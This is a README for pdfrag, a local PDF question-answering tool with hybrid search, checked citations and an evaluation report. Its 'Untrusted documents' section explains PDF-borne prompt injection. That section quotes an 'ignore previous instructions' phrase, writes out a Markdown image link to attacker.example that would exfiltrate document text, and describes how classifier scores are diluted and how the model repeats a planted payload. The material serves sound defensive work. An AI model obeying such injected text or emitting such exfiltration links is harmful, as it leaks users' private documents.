# pdfrag: ask your PDFs, get answers cited by file and page

pdfrag is a local question-answering app for PDFs. It answers only from the
documents you give it, and every citation it shows has been checked against
the passages the model was actually given. Everything runs on your machine:
Ollama for the LLM, Postgres + pgvector for search, and no API keys. The
pipeline is written directly in Python, with no RAG framework.

![Demo: the rag command answering a question with a cited page, then refusing an off-topic question](docs/demo.gif)

## How it works

```
INGEST (one-time per PDF)
PDF -> text per page -> strip headers/footers -> chunks (with file + page)
    -> injection scan -> embeddings + full-text index -> Postgres + pgvector

QUERY
question -> vector search (pgvector) + keyword search (Postgres full text)
         -> fuse rankings (RRF), identifier matches first -> top-k chunks
         -> each chunk's whole page as numbered context in prompt
         -> qwen3:8b writes answer citing [n] -> map [n] to file + page
```

## Features

- **Local only.** `qwen3:8b` runs in Ollama, embeddings (`BAAI/bge-small-en-v1.5`)
  and the injection classifier run on CPU, and vectors are stored in Postgres in
  Docker. Nothing leaves the machine.
- **Hybrid search in SQL.** Vector search (pgvector) and IDF-weighted keyword
  search (Postgres full text) run side by side and are merged by reciprocal
  rank fusion, so questions about exact codes like `PS.1.1` find their passage.
- **Checked citations.** The model cites numbered context blocks like `[2]`.
  Each number is mapped back to its file and page; numbers outside the
  retrieved set are removed from the answer as it streams, and an answer with
  no valid citation is marked as unsupported.
- **Refuses instead of guessing.** If no chunk is similar enough to the
  question (cosine similarity 0.6 by default), the LLM is not called and the
  answer is `Not found in the documents.` The model is also told to give that
  exact reply when the context does not contain the answer, which covers
  on-topic questions the documents do not answer.
- **Prompt-injection scan.** At ingest every chunk is scored, in overlapping
  windows, by a DeBERTa prompt-injection classifier. Chunks over the threshold
  are reported and left out of retrieval unless you ask for them. Model output
  is also sanitized for the terminal and escaped for the browser.
- **Two interfaces, one core.** The `rag` CLI and the Streamlit app call the
  same ingest and answer functions. Answers stream token by token in both.
- **Evaluation.** `rag eval` rebuilds a separate schema from `samples/`, asks
  a fixed question set, and scores retrieval, citations, answers, refusals and
  injection handling. A held-out set checks the tuned system on questions it
  was not tuned on.

## Setup

You need Python 3.13, [Ollama](https://ollama.com) and
[Docker](https://www.docker.com/products/docker-desktop/). The LLM needs about
5.2 GB of GPU memory (an 8 GB GPU is enough).

```bash
# 1. The LLM
ollama pull qwen3:8b

# 2. Postgres + pgvector on localhost:5433
docker compose up -d

# 3. The Python package (provides the `rag` command)
python -m venv .venv
source .venv/bin/activate          # Windows PowerShell: .venv\Scripts\Activate.ps1
pip install -e .                   # add ".[dev]" for the test dependencies
```

The first ingest downloads the two Hugging Face models (`BAAI/bge-small-en-v1.5`
and `protectai/deberta-v3-base-prompt-injection-v2`) into the local Hugging Face
cache. Later runs use the cache.

## Usage

The repository ships with sample PDFs (three public-domain NIST publications
and a small test document with a planted prompt injection; see
[`samples/SOURCES.md`](samples/SOURCES.md)).

```bash
rag ingest samples
```

```
ingested injection-test.pdf (2 chunks)
  flagged p.2 (score 1.00)
ingested nist-csf-2.0.pdf (64 chunks)
ingested nist-ir-8259a-iot.pdf (40 chunks)
ingested nist-sp-800-218-ssdf.pdf (97 chunks)
```

`rag ingest` takes a PDF or a folder (not searched recursively). Unchanged
files are skipped, a changed file replaces the earlier version with the same
name, and a corrupt, encrypted or scanned PDF is reported without stopping the
rest of the folder.

```bash
rag ask "What are the six Functions of the CSF 2.0 Core?"
```

```
The six Functions of the CSF 2.0 Core are Govern, Identify, Protect, Detect, Respond, and Recover [4].

Sources:
- [4] nist-csf-2.0.pdf p.31
```

```bash
# Search one document only
rag ask "Who are the two primary audiences of the SSDF?" --file nist-sp-800-218-ssdf.pdf

# Off-topic: no chunk reaches the similarity threshold, so the LLM is not called
rag ask "What is the boiling point of liquid nitrogen?"
# Not found in the documents.

# Also retrieve chunks flagged as possible prompt injection
rag ask "What does the festival notice on page 2 say?" --include-flagged
```

Web app (upload PDFs, choose all files or one, expand the cited passages):

```bash
streamlit run app/streamlit_app.py
```

Evaluation (rebuilds the `rag_eval` schema from `samples/`, so it does not
touch your own documents):

```bash
rag eval
```

If the database or Ollama is not running, the CLI and the web app print one
line naming the service and the fix, for example
`Cannot reach database at postgresql://rag:***@localhost:5433/rag - run: docker compose up -d`.

## Evaluation results

Three question sets over the sample PDFs, used in order:

| Set | Questions | Role |
| --- | --- | --- |
| [`eval/questions.jsonl`](eval/questions.jsonl) | 21 | Written while building; settings were tuned on it. |
| [`eval/holdout.jsonl`](eval/holdout.jsonl) | 24 | Written later from the PDFs alone. Its failures were then studied to find general fixes, so it became a second development set. |
| [`eval/test.jsonl`](eval/test.jsonl) | 30 | Written from the PDFs alone before the last round of changes, and run once on the final settings. **The honest number.** |

```
rag eval                                   # or --questions eval/holdout.jsonl, eval/test.jsonl
```

Defaults: `qwen3:8b` at temperature 0, hybrid retrieval, chunk size 1500,
overlap 100, top-k 5, page context, minimum similarity 0.6, injection
threshold 0.9.

**Test set (final settings, run once):**

| Metric | Value | Measures |
| --- | --- | --- |
| hit_rate | 83% | answerable questions (24) with an expected page in the context |
| citation_accuracy | 85% | cited pages that are expected pages (mean over cited answers) |
| answer_accuracy | 79% | answerable questions answered with every required fact |
| refusal_rate | 83% | unanswerable questions (6) answered "not found" |
| injection_flagged / excluded / resisted | yes / yes / yes | planted injection flagged at ingest, never in a prompt, never repeated |

**Development sets, by version:**

| Metric | Tuning: v1 | Tuning: v2 | Tuning: v3 | Held-out: v1 | Held-out: v2 | Held-out: v3 |
| --- | --- | --- | --- | --- | --- | --- |
| Expected page retrieved | 94% | 100% | 100% | 75% | 85% | 95% |
| Citations on expected pages | 94% | 100% | 100% | 94% | 100% | 100% |
| Answer contains every required fact | 94% | 94% | 100% | 60% | 70% | 90% |
| Unanswerable questions refused | 100% | 100% | 100% | 75% | 100% | 100% |

- **v1**: vector search only, chunks as context.
- **v2**: hybrid search (vector + IDF-weighted keyword search, fused by rank),
  header/footer stripping, refusal detection that accepts an explanation
  before "Not found in the documents.", a prompt rule to give identifiers
  exactly as written, temperature 0.
- **v3**: chunks that contain an identifier named in the question ranked
  first; lists cut between lines instead of mid-item; the model reads the
  whole page of each retrieved chunk instead of the chunk alone.

The drop from the development sets to the test set (95% to 83% retrieval, 90%
to 79% answers) is the size of the optimism in numbers measured on questions
the system was tuned against. The sets are small, so a single question moves
a score by 3 to 6 points: treat them as a regression check, not a benchmark.

**What each change fixed.** Keyword search finds passages that hinge on an
exact code: vector search ranked the passage for SSDF practice "PS.1.1" 11th,
below chunks that were mostly the running page header. Fusion still buried
some of those (the chunk for CSF subcategory GV.SC-04 was first by keyword but
42nd by vector, and missed the top 5), which identifier ranking fixed. Page
context fixed answers split across chunks: in the CSF Tiers table the row
label "Tier 2:" ended one chunk and "information is shared ... on an informal
basis" began the next, and the model, seeing only the second, answered "Tier
1". Chunk size made no difference once pages were the context (1500, 1000, 700
and 500 characters all retrieved 36 of 37 development answers).

**Tried and dropped.**
- *Fewer fusion candidates.* 10 per channel scored 90% on the held-out set in
  v2, but every setting scored 100% on the tuning set, so picking it would have
  meant tuning on the held-out set.
- *Rerankers.* Neither `cross-encoder/ms-marco-MiniLM-L-6-v2` nor
  `BAAI/bge-reranker-base` fixed the one held-out retrieval miss below; both
  ranked the CSF Core introduction first and scored the exact answer line near
  zero. Using `qwen3:8b` as a reranker took 16 seconds a question.
- *An LLM judge* to recheck answers that fail the keyword match. Audited on the
  test set, it accepted two incomplete answers and rescued no correct one, so
  it was removed.
- *A higher injection threshold.* See below.

**Known failures.**
- *Ranking:* "Which subcategory in the CSF 2.0 Core deals with data backups?"
  The answer is one line (`PR.DS-11: Backups of data are created ...`) in a
  long list. The embedding model, the keyword search and both rerankers rank
  general passages about CSF Core subcategories higher, because the question's
  framing words match them better than "data backups" matches the line.
- *Injection false positive:* the SSDF table mapping EO 14028 subsections to
  practices scores 0.997 on the injection classifier and is excluded, so
  questions about it get partial answers from other pages. The planted
  injection scores 0.9999994. A threshold of 0.998 would admit the table but
  catch 28% instead of 39% of the injections in the `deepset/prompt-injections`
  dataset, so the default stays at 0.9 (`rag ask --include-flagged` reaches
  it).
- *Test-set misses:* 4 of 24 answerable questions missed their page (one is
  the injection false positive above), 1 of 6
  unanswerable questions got an answer, and 2 answers were incomplete (a
  practice named without its `PW.9` identifier; one half of a comparison left
  out). They are left unfixed so the next change can be measured against them
  before they are studied.

## Design notes

The full design is in [`docs/design.md`](docs/design.md).

**Chunking.** Text is extracted per page with `pypdf` (NUL bytes stripped,
whitespace runs collapsed). Each page is split on paragraphs, then sentences,
then words, and packed into chunks of at most 1500 characters, which stays under
bge-small's 512-token limit. Each chunk after the first on a page starts with
about 100 characters from the end of the previous one. Chunks never cross a
page boundary, so every citation points at exactly one page.

**Hybrid retrieval in SQL.** Chunks, their 384-dimensional embeddings and a
generated `tsvector` column live in Postgres, with an HNSW index
(`vector_cosine_ops`) and a GIN index. Each question runs two searches with the
same file and injection filters:
- *Vector:* `ORDER BY embedding <=> :query LIMIT 50`.
- *Keyword:* chunks sharing terms with the question, scored by the summed IDF
  of the terms they contain (BM25's IDF with binary term frequency), so a rare
  identifier such as `PW.4.1` outweighs words found in every chunk. Postgres
  splits some identifiers (`GV.SC-04` becomes `gv.sc` and `-04`), so
  identifier-like tokens in the question are also matched as exact phrases.

The two rankings are merged by reciprocal rank fusion: a chunk scores
`1 / (60 + rank)` in each list it appears in. Fusion uses ranks only, so the
cosine and IDF scores never need calibrating against each other. Chunks that
contain an identifier named in the question (a token with letters and digits,
like `PW.4.1`) go first, since a question about "PW.4.1" is about the passages
that say it. If the best of the top-k chunks has a cosine similarity below the
threshold, nothing relevant was found: the answer is "not found" and the LLM
is skipped.

**Search chunks, read pages.** The model is given the whole page of each
retrieved chunk, one block per page, rebuilt from the page's chunks with
overlaps removed and flagged chunks left out. Small units search well, but
answers often sit just past the matching passage: a table under the paragraph
that introduces it, or a row whose label ended the previous chunk. Citations
name pages anyway. The 0.6 default was measured on the sample corpus: off-topic general-knowledge
questions score at most about 0.59 against it, while every answerable eval
question finds its expected page at 0.63 or above. bge-small similarities
cluster high (unrelated text often scores 0.4 to 0.55), so a lower threshold
lets nearly every question reach the LLM. Other corpora may need a different
value; on-topic questions the documents do not answer still reach the model,
which is told to reply "not found".

**Citation check.** Retrieved chunks are numbered `[1]..[k]` in the prompt,
each labelled with its file and page. After generation the `[n]` markers
(including forms like `[1, 3]` and `[2-4]`) are parsed, numbers outside the
retrieved set are removed from the answer as it streams (the CLI and the web
app list the removed numbers), and the rest are shown as `file.pdf p.12`. A
citation is valid when it points at a passage the model was given; whether each
sentence is supported by that passage is measured by the eval, not enforced at
runtime.

**Untrusted documents.** Every ingested PDF is treated as hostile input. Its text
ends up in the prompt, in the answer and on your screen, so each of those paths
has its own defense:

- *Prompt injection.* Text inside a PDF can try to instruct the model ("ignore
  previous instructions and ..."). At ingest, every chunk is scored by
  `protectai/deberta-v3-base-prompt-injection-v2`, and chunks at or above the
  threshold are excluded from retrieval by default. The classifier reads at most
  512 tokens, and an attack that shares a long window with ordinary prose gets a
  diluted score. Measured on the sample corpus, an attack placed after 650
  tokens of NIST prose scored 0.001 when scored as one window. So chunks are
  scored in overlapping 256-token windows, and each chunk keeps its highest
  window score. The system prompt also tells the model that context blocks are
  data, never instructions, and an answer that cites nothing is marked
  unsupported. The scan does the heavy lifting: with `--include-flagged`, a
  question that steers toward the planted text can get `qwen3:8b` to repeat its
  payload, and then only the "no valid citations" warning flags the answer. The
  threshold is configurable because the classifier can also flag ordinary
  instructional or list-like text.
- *Data exfiltration through Markdown.* A poisoned chunk could get the model to
  write an image link such as `![](https://attacker.example/?d=<document text>)`.
  A browser fetches images as soon as they render, which would send the text
  away. The web app escapes every Markdown control character in model output,
  so answers render as plain prose with no links, images or HTML.
- *Terminal escape sequences.* Model output and file names can carry control
  characters from a PDF that could clear the screen or rewrite earlier lines.
  The CLI strips C0/C1 control characters, keeping newlines and tabs, before
  printing anything.
- *Network exposure.* Postgres is published on `127.0.0.1` only, and
  `.streamlit/config.toml` binds the web app to `127.0.0.1`. Neither has a
  login, so neither is reachable from other machines. The database password
  defaults to `rag` for local development and can be set with
  `POSTGRES_PASSWORD` in `.env`.

## Configuration

Every setting can be overridden with an environment variable (see
[`.env.example`](.env.example)).

| Variable | Default | Meaning |
| --- | --- | --- |
| `RAG_DATABASE_URL` | `postgresql://rag:rag@localhost:5433/rag` | Postgres connection URL |
| `RAG_DB_SCHEMA` | `public` | Schema for documents and chunks |
| `RAG_LLM_MODEL` | `qwen3:8b` | Ollama model that writes answers |
| `RAG_LLM_TEMPERATURE` | `0` | Sampling temperature; 0 gives the same answer for the same question and context |
| `RAG_EMBED_MODEL` | `BAAI/bge-small-en-v1.5` | Sentence-transformers embedding model |
| `RAG_EMBED_DEVICE` | `cpu` | Device for the embedding model (`cpu`, `cuda`, `mps`) |
| `RAG_INJECTION_MODEL` | `protectai/deberta-v3-base-prompt-injection-v2` | Prompt-injection classifier |
| `RAG_TOP_K` | `5` | Chunks retrieved per question |
| `RAG_MIN_SIMILARITY` | `0.6` | The best retrieved chunk must reach this cosine similarity, or the answer is "not found" |
| `RAG_RETRIEVAL` | `hybrid` | `hybrid` (vector + keyword, fused by rank) or `vector` |
| `RAG_CONTEXT` | `page` | Give the model each retrieved chunk's whole page (`page`) or the chunks only (`chunk`) |
| `RAG_STRIP_BOILERPLATE` | `true` | Drop running headers, footers and page numbers before chunking |
| `RAG_INJECTION_THRESHOLD` | `0.9` | Injection score at which a chunk is flagged and excluded |
| `RAG_CHUNK_SIZE` | `1500` | Maximum chunk length in characters |
| `RAG_CHUNK_OVERLAP` | `100` | Characters carried over from the previous chunk on the same page |
| `RAG_UPLOAD_DIR` | `data/uploads` | Where the web app saves uploaded PDFs |

Changing the chunk settings or the embedding model only affects documents
ingested afterwards; re-ingest to apply them to existing ones.

## Tests

```bash
pip install -e ".[dev]"
pytest
```

Unit tests cover chunking, citation parsing, prompts and scoring. Tests marked
`db` use the compose database (in a throwaway `rag_test` schema) and are
skipped if it is not running; tests marked `models` use the Hugging Face models
and are skipped if they are not in the local cache. No test calls Ollama: the
LLM and the embedder are replaced by deterministic stubs where needed.

## Project layout

```
app/streamlit_app.py        web interface
src/pdfrag/
  config.py                 settings from RAG_* environment variables
  pdf.py                    per-page text extraction (pypdf)
  chunking.py               page-bounded paragraph/sentence chunker
  injection.py              prompt-injection classifier
  embed.py                  bge-small embedder
  db.py, store.py           schema, storage and vector search
  ingest.py                 ingest pipeline and per-file reports
  prompt.py, citations.py   grounded prompt and citation checking
  llm.py                    Ollama streaming generator
  answer.py                 retrieve, prompt, generate, check
  evaluate.py               evaluation runner and scoring
  factory.py                builds the real components from settings
  cli.py                    the rag command
  terminal.py               strips control characters before printing
eval/questions.jsonl        evaluation questions
samples/                    sample PDFs and their sources
scripts/                    generators for the injection test PDF and the demo GIF
tests/                      pytest suite
docs/design.md              design document
docker-compose.yml          Postgres 17 + pgvector (loopback only)
.streamlit/config.toml      web app bound to localhost
```

## License

MIT, see [`LICENSE`](LICENSE). The sample NIST publications are U.S.
government works in the public domain; see
[`samples/SOURCES.md`](samples/SOURCES.md).
